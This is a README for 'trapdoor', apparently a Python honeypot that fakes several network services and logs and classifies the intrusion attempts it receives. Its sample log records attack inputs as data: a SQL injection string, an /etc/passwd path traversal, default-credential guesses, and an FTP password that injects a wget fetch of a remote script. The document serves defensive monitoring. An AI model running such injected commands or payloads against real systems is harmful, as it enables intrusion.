# 🚪 trapdoor

opens a bunch of fake doors on ur box and watches who walks in.

ssh, telnet, ftp, http, mysql. they all *look* real. none of them are. every knock, every password, every sketchy url gets logged and tagged live.

no deps. one file. pure python stdlib.

```
  ████████╗██████╗  █████╗ ██████╗ ██████╗  ██████╗  ██████╗ ██████╗
  ╚══██╔══╝██╔══██╗██╔══██╗██╔══██╗██╔══██╗██╔═══██╗██╔═══██╗██╔══██╗
     ██║   ██████╔╝███████║██████╔╝██║  ██║██║   ██║██║   ██║██████╔╝
     ██║   ██╔══██╗██╔══██║██╔═══╝ ██║  ██║██║   ██║██║   ██║██╔══██╗
     ██║   ██║  ██║██║  ██║██║     ██████╔╝╚██████╔╝╚██████╔╝██║  ██║
     ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═════╝  ╚═════╝  ╚═════╝ ╚═╝  ╚═╝
  doors are open. come on in.

02:52:57  10.0.0.66        http    GET /.env [ENV_HUNTER, SCANNER]
02:52:57  10.0.0.66        http    GET /index.php?id=1'%20OR%201=1--%20 [SQLI, SCANNER]
02:52:57  10.0.0.66        http    GET /../../etc/passwd [PATH_TRAVERSAL, SCANNER]
02:52:57  10.0.0.66        http    POST /login  body='user=admin&pass=admin123' [BRUTE_FORCE, DEFAULT_CREDS]
02:52:57  10.0.0.66        ssh     client says: SSH-2.0-libssh_0.9.6 [SCANNER]
02:52:58  10.0.0.66        telnet  tried 'root' / 'toor' [BRUTE_FORCE, DEFAULT_CREDS]
02:53:00  10.0.0.66        telnet  tried 'pi' / 'raspberry' [BRUTE_FORCE, DEFAULT_CREDS]
02:53:06  10.0.0.66        ftp     tried 'anonymous' / ';wget http://x/a.sh' [BRUTE_FORCE, RCE_ATTEMPT]
02:53:11  10.0.0.66        mysql   login as 'sa' [BRUTE_FORCE]
```
*(real output from testing it on myself. 10/10 would get caught again)*

## the doors

| door | default port | what they see | what i get |
|---|---|---|---|
| ssh | 2222 | `OpenSSH_8.9p1 Ubuntu` banner | their client/tool version |
| telnet | 2323 | ubuntu login prompt | every user/pass they try (3 tries, all fail lol) |
| ftp | 2121 | `vsFTPd 3.0.5` | creds, incl. the "password" that's actually a wget payload |
| http | 8080 | an "Admin Panel" login page. for every url. it's the only page | method, path, user-agent, POST body |
| mysql | 3306 | real MySQL 8 greeting packet | the username they log in as |

## what it tags

`SCANNER` nmap/masscan/zgrab/nikto/sqlmap/etc · `BRUTE_FORCE` · `DEFAULT_CREDS` root/admin/123456 gang · `SQLI` · `XSS` · `PATH_TRAVERSAL` · `ENV_HUNTER` people looking for ur `.env` · `WP_ENJOYER` · `ADMIN_HUNTER` · `RCE_ATTEMPT` shell injection in usernames/passwords/urls

url-encoded payloads get decoded before checking, so `%27%20OR%201=1` doesn't sneak past.

## run it

```bash
python3 trapdoor.py                       # open all doors, live feed
python3 trapdoor.py --only ssh http       # just some
python3 trapdoor.py --ssh-port 22         # real ports need sudo
python3 trapdoor.py --stats               # hall of shame
```

`--stats` gives u the leaderboard: most persistent ips, favourite doors, the actual passwords bots tried, and the paths they went hunting for.

everything lands in `trapdoor.jsonl` (one json event per line), so it's easy to throw into a SIEM / Splunk / Elastic later.

## is it safe tho

yeah, nothing behind the doors is real:
- no shell, no file access, nothing ever gets executed. input just gets logged
- 2KB read limit, 20s timeout per step, max 200 connections at once
- control characters get stripped before printing, so nobody can mess with ur terminal through the logs
- 1.5s delay after every failed login. bots hate this one trick

best on a cheap VPS or a lab VM, not ur main machine. and **only run it on boxes u own.** dont be weird.

## why
wanted to see what actually hits a box when it's sitting on the internet. spoiler (from literally every honeypot ever): it's mostly bots trying `root:123456`.

---
built by [rax](https://github.com/J9ZB) · if ur reading the source, the comments are part of the experience
